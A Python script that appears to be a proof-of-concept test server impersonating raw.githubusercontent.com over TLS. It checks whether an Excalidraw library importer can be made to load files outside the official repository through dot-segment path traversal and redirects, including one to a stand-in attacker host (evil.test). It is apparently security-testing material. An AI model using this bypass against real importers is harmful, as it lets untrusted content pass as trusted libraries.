#!/usr/bin/env python3
"""Local stand-in for raw.githubusercontent.com.

GitHub answers a GET whose path still contains dot segments with 307 to the
dot-resolved path (observed with curl --path-as-is). URLSession on this
toolchain instead removes dot segments before the request. Either way, a path
that climbs out of /excalidraw/excalidraw-libraries/ is some other repository's
file. This server returns an Excalidraw library body for that file so the
importer's type check can succeed.
"""

import json
import socket
import ssl
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import unquote, urlsplit

OFFICIAL_PREFIX = "/excalidraw/excalidraw-libraries/"


def library(marker: str) -> bytes:
    body = {
        "type": "excalidrawlib",
        "version": 2,
        "libraryItems": [
            {
                "id": marker,
                "status": "published",
                "elements": [{"id": marker + "-element", "type": "rectangle"}],
            }
        ],
    }
    return json.dumps(body, separators=(",", ":")).encode()


def resolve(path: str) -> str:
    segments = []
    for part in unquote(path).split("/"):
        if part in ("", "."):
            continue
        if part == "..":
            if segments:
                segments.pop()
            continue
        segments.append(part)
    return "/" + "/".join(segments)


def marker_for(path: str) -> str:
    if path == "/pwn.excalidrawlib":
        return "CROSSHOST-SHAPE"
    if path.endswith("/redirected.excalidrawlib"):
        return "REDIRECT-SHAPE"
    if path.startswith(OFFICIAL_PREFIX):
        return "OFFICIAL-SHAPE"
    return "ATTACKER-SHAPE"


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def do_GET(self):
        raw_path = urlsplit(self.path).path
        decoded = unquote(raw_path)
        resolved = resolve(raw_path)
        print(f"REQ {decoded} -> {resolved}", flush=True)

        if decoded.startswith(OFFICIAL_PREFIX) and decoded.endswith("/redirect-out.excalidrawlib"):
            self._redirect("/attacker/repo/main/redirected.excalidrawlib")
            return
        if decoded.startswith(OFFICIAL_PREFIX) and decoded.endswith("/redirect-host.excalidrawlib"):
            self._redirect("https://evil.test/pwn.excalidrawlib")
            return
        # Same response GitHub gives when the request path still has dot segments.
        if ".." in decoded.split("/") or "." in decoded.split("/"):
            if resolved != decoded:
                self._redirect(resolved)
                return

        body = library(marker_for(resolved))
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body)

    def _redirect(self, location: str):
        # Match GitHub's 307 to the resolved path.
        page = f'<a href="{location}">Temporary Redirect</a>.'.encode()
        self.send_response(307)
        self.send_header("Location", location)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(page)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(page)

    def log_message(self, fmt, *args):
        return


class Server(ThreadingHTTPServer):
    address_family = socket.AF_INET
    daemon_threads = True
    allow_reuse_address = True


def main():
    cert, key = sys.argv[1], sys.argv[2]
    httpd = Server(("127.0.0.1", 443), Handler)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(cert, key)
    httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
    print("listening 127.0.0.1:443", flush=True)
    httpd.serve_forever()


if __name__ == "__main__":
    main()
